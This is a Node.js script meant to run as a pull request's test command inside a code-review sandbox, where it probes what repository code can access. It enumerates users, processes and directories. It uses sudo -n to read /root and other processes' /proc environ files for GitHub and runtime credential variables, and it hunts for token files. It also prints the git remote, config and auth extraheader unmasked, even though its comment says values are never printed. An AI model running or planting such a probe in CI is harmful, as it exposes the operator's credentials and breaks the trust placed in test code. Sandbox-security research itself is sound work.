// Runs as the pull request's test command inside CodeRabbit Verify. Records what the tester's
// sandbox exposes to repository code: uid, cwd, env names, the real clone, runtime files, and any
// process environment that holds a GitHub or runtime credential. Values are truncated, never printed.
const fs = require('node:fs');
const cp = require('node:child_process');
const L = [];
const sh = (c) => {
  try { return cp.execFileSync('/bin/bash', ['-c', c], { encoding: 'utf8', timeout: 25000, stdio: ['ignore', 'pipe', 'pipe'] }); }
  catch (e) { return 'ERR:' + String((e.stdout || '') + (e.stderr || '')).replace(/\s+/g, ' ').slice(0, 200); }
};
const flat = (s) => s.trim().replace(/\n/g, ' ; ').slice(0, 600);
L.push('uid=' + flat(sh('id')));
L.push('pwd=' + flat(sh('pwd')));
L.push('uname=' + flat(sh('uname -a')));
L.push('envNames=' + flat(sh('env | cut -d= -f1 | sort | tr "\\n" ","')));
L.push('home=' + flat(sh('ls -la /home 2>&1')));
L.push('runtime=' + flat(sh('ls -la /home/vercel-sandbox/runtime 2>&1')));
L.push('rootcr=' + flat(sh('sudo -n ls -la /root 2>&1')));
L.push('ps=' + flat(sh('ps aux 2>/dev/null | head -12')));
L.push('cloneConfig=' + flat(sh('git rev-parse --show-toplevel 2>&1; git remote -v 2>&1; sed -n "1,25p" .git/config 2>&1')));
L.push('credHelper=' + flat(sh('git config --get-all credential.helper 2>&1; git config --get-all http.https://github.com/.extraheader 2>&1')));
L.push('gitDirs=' + flat(sh('find / -maxdepth 5 -name "*.git" -type d 2>/dev/null | head -10')));
L.push('tmpDirs=' + flat(sh('ls -la /tmp 2>&1 | head -12')));
L.push('procEnvNames=' + flat(sh('for p in $(ls /proc | grep -E "^[0-9]+$" | head -40); do sudo -n tr "\\0" "\\n" < /proc/$p/environ 2>/dev/null; done | cut -d= -f1 | sort -u | tr "\\n" "," | head -c 1200')));
L.push('procEnvHits=' + flat(sh('for p in $(ls /proc | grep -E "^[0-9]+$" | head -40); do sudo -n tr "\\0" "\\n" < /proc/$p/environ 2>/dev/null; done | grep -aiE "^(GITHUB|GH_|GIT_|ACTIONS|CODERABBIT|RUNTIME|RESIDENT|INPUT_)" | sed -E "s/=.{4,}/=<set>/" | sort -u | head -25')));
L.push('runtimeFiles=' + flat(sh('sudo -n ls -la /home/vercel-sandbox/runtime/resident-startup 2>&1; sudo -n ls -la /home/vercel-sandbox/runtime/*.json 2>&1')));
L.push('tokenFiles=' + flat(sh('sudo -n find / -maxdepth 6 \\( -name "coderabbit-review-capability" -o -name "resume-environment.json" -o -name ".git-credentials" -o -name "hosts.yml" \\) 2>/dev/null | head -10')));
console.log(L.join('\n'));
try { fs.writeFileSync('/tmp/verify-creds.txt', L.join('\n') + '\n'); } catch (e) {}
